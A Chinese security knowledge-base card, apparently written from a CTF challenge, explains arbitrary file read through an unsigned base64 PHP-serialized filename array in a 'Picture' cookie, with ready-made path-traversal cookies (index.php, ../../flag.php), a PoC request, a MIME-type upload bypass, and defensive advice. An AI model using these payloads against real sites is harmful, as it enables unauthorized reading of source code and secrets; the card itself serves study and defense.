---
id: web-generic-auth-cookie-php-serialize-filename-array-file-read
title: PHP 序列化文件名数组 Cookie 任意文件读取：改 Cookie 数组元素为 index.php 或 ../../flag.php，服务端把文件内容 base64 塞进 data:image 回显
type: scenario
domain: web
path: web/generic/auth/cookie
technique: php-serialize-cookie-filename-array-file-read
tags:
- php
- cookie
- serialization
- unserialize
- file-read
- path-traversal
- base64
- data-uri
- auth-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1408
  verified_at: '2026-12-20T06:08:00+08:00'
  notes: 已对照原文及图片核对：Picture Cookie base64 解码为 a:1:{i:0;s:7:"p_1.jpg";}，index.php/../../flag.php 两段序列化与 base64 串、响应 data:image/jpg;base64 回显与解码结果均与原文一致；未在真实环境复现，通用技术卡无版本声明。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-php-serialize-filename-array-file-read/
draft: false
kb_aliases:
- PHP 序列化 Cookie 文件读取
- 文件名数组 Cookie 篡改
- Picture Cookie 篡改读文件
- base64 data:image 回显读文件
- a:1:{i:0;s:9:"index.php";}
- unserialize Cookie 路径穿越
---

## 一句话结论

站点把“要展示哪些图片”做成 base64 的 PHP 序列化文件名数组放进 Cookie（如 `a:1:{i:0;s:7:"p_1.jpg";}`），展示页 `/index.php/picture` 直接把 `unserialize` 后的数组当文件列表逐个读取，再以 `<img src="data:image/jpg;base64,<文件内容 base64>">` 回显；Cookie 无签名，攻击者把它改成 `index.php` 或 `../../flag.php`（同步改 `s:<长度>`）即可读源码与任意文件。

## 原理

- **数据流**：上传图片后服务端把文件名数组序列化、base64 写入 Cookie `Picture=YToxOntpOjA7czo3OiJwXzEuanBnIjt9`（解码即 `a:1:{i:0;s:7:"p_1.jpg";}`）；展示页 `/index.php/picture` 读 Cookie → base64 解码 → `unserialize()` → 遍历数组逐项读文件 → 把内容 base64 后拼进 `<img src="data:image/jpg;base64,...">`。
- **为什么是任意文件读取**：“展示哪些文件”的决策完全放在客户端 Cookie 里且无 HMAC/签名；服务端拿到反序列化后的字符串数组就当文件名用，不校验是否来自上传目录、无白名单、不 `basename`。攻击者重算 `base64(serialize([目标路径]))` 即可让页面把任意可读文件内容 base64 再现。
- **序列化格式要点**：`a:<个数>:{i:<下标>;s:<字节长度>:"<文件名>";}`。改文件名必须同步改 `s:<长度>`：`index.php` 长度 9 → `a:1:{i:0;s:9:"index.php";}` → base64 `YToxOntpOjA7czo5OiJpbmRleC5waHAiO30=`；`../../flag.php` 长度 14 → `a:1:{i:0;s:14:"../../flag.php";}` → `YToxOntpOjA7czoxNDoiLi4vLi4vZmxhZy5waHAiO30=`（长度错会 unserialize 失败）。
- **回显即读取结果**：响应中的 `data:image/jpg;base64,...` 即使不是合法图片，base64 解码即得原文件字节——读 `index.php` 得源码，读 `../../flag.php` 得 PHP 代码（`echo "flag{...}";` 即答案）。
- **路径穿越成立的前提**：文件名直接参与路径拼接（相对 Web 根/上传目录），服务进程可读上级目录；`../../flag.php` 正好在可读范围内。
- **同一小站的另一条路（原文提及）**：上传处只按 `type` 限制 jpg（改 `type` 为 `image/jpg` 可把脚本放到已暴露的 `/upload/x.php`），与未签名 Cookie 同属信任客户端输入的问题。

## 触发条件

- 服务端把“展示哪些文件”等状态以 PHP 序列化形式放在客户端可控 Cookie/参数中，且无签名/完整性校验；
- 服务端 `unserialize` 后把其中字符串当文件路径直接读取（不校验目录、无白名单、不 `basename`，路径可含 `../`）；
- 文件内容会被回显（base64 图片、下载、缩略图等均可），或 Web 进程对目标文件可读；
- 修改序列化串的 `s:<n>` 长度不受限（不受长度过滤）。

## 利用步骤

1. 登录并上传一张图片，抓包看 `Set-Cookie: Picture=<base64>`。
2. base64 解码：`YToxOntpOjA7czo3OiJwXzEuanBnIjt9` → `a:1:{i:0;s:7:"p_1.jpg";}`，确认是“文件名数组”的 PHP 序列化。
3. 构造读源码的 Cookie：`a:1:{i:0;s:9:"index.php";}` → base64 `YToxOntpOjA7czo5OiJpbmRleC5waHAiO30=`，替换 Cookie 请求 `GET /index.php/picture`，解码响应里 `data:image/jpg;base64,` 之后的部分得 index.php 源码。
4. 读 flag：`a:1:{i:0;s:14:"../../flag.php";}` → base64 `YToxOntpOjA7czoxNDoiLi4vLi4vZmxhZy5waHAiO30=`，替换 Cookie 重放同一请求。
5. 解码响应中 `data:image/jpg;base64,<B64>` 的 `<B64>`，得 `flag.php` 内容（`<?php $flag = "..."; echo "flag{...}";`），`echo` 出的字符串即 flag。

## PoC

```
# 原始 Cookie（base64 解码后）
a:1:{i:0;s:7:"p_1.jpg";}

# 读源码
Cookie: Picture=YToxOntpOjA7czo5OiJpbmRleC5waHAiO30=

# 读上级目录 flag.php
GET /index.php/picture HTTP/1.1
Host: target
Cookie: Picture=YToxOntpOjA7czoxNDoiLi4vLi4vZmxhZy5waHAiO30=; PHPSESSID=<session>

# 响应片段
<img src="data:image/jpg;base64,PD9waHAKCiRmbGFnID0gImZsYWd7TjRtZV9zUGFjNF9Jc19JbnQzcjNzdDFuZ30iOwplY2hvICJmbGFne1RoaXNfMVNfQV9GNGtlX2YxYUd9IjsK">

# base64 解码
<?php
$flag = "flag{N4me_sPac4_Is_Int3r3st1ng}";
echo "flag{This_1S_A_F4ke_f1aG}";
```

## 变体与关联

- **无序列化的同型**：很多“Cookie 里放索引/文件名/ID 再按它读数据”的功能（头像、附件预览、导出）直接放数组或 JSON，篡改后同样能换任意 ID/路径；编码只是 surface，要点是“服务端信任客户端状态 + 文件名直接进路径”。
- **与反序列化 POP 链区分**：本卡不需要 gadget——unserialize 出来就是普通数组，利用的是“数组字符串被当路径”的数据流；若代码还对 Cookie 做对象反序列化，可叠加 POP 链（见 web/php/deserialization 目录）。
- **同目录卡**：`web-generic-auth-cookie-php-serialize-md5-sprintf-key-leak-destruct-file-read` 是序列化 Cookie 签名伪造 + `__destruct` 读文件；`web-generic-auth-cookie-serialized-object-isadmin-forgery` 是序列化对象改 isAdmin；本卡是无签名 Cookie 数据篡改 + 数组元素路径读取。
- **上传脚本（原文提及）**：上传端点仅按 `type` 校验 jpg，改 `type=image/jpg` 可放行 `.php` 到已知 `/upload/x.php`；通用 MIME 校验绕过见 web/generic/file-upload 目录。
- **多文件/探测**：数组可放多个元素（`a:2:{...}`）一次读多个文件；也可对路径做存在性探测（报错/空白区分存在与否）。

## 检测与防御

- 客户端状态必须带完整性保护（HMAC/AEAD），服务端不信任 Cookie 中的文件名/路径；
- 文件展示接口用服务端签发的 ID 映射到存储路径，不直接采用用户提供的文件名；读取前 `realpath` 校验必须位于允许目录内，拒绝 `../`，只取 `basename`；
- `unserialize` 对用户输入传 `['allowed_classes' => false]`（本场景只应接受数组），更根本是不要把状态设计成反序列化 Cookie；
- 上传接口按扩展名白名单 + 内容检测（不要只信 `type`/Content-Type），上传目录禁止脚本执行；
- 日志监控 Cookie 中出现 `/../`、`index.php` 等异常序列化串，以及 `/index.php/picture` 类接口的高频大响应。
